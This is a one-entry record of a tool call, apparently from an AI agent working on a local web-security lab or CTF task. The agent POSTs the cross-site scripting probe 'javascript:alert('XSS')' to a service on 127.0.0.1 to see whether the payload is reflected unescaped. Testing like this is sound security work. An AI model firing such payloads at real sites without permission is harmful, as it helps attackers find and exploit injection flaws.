# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if javascript: payload is reflected unescaped","directly_call_identifier":"xss_payload_3_javascript","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","keyword":"javascript","method":"POST","post-params":"solution=javascript:alert('XSS')","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32860/page"}}
```

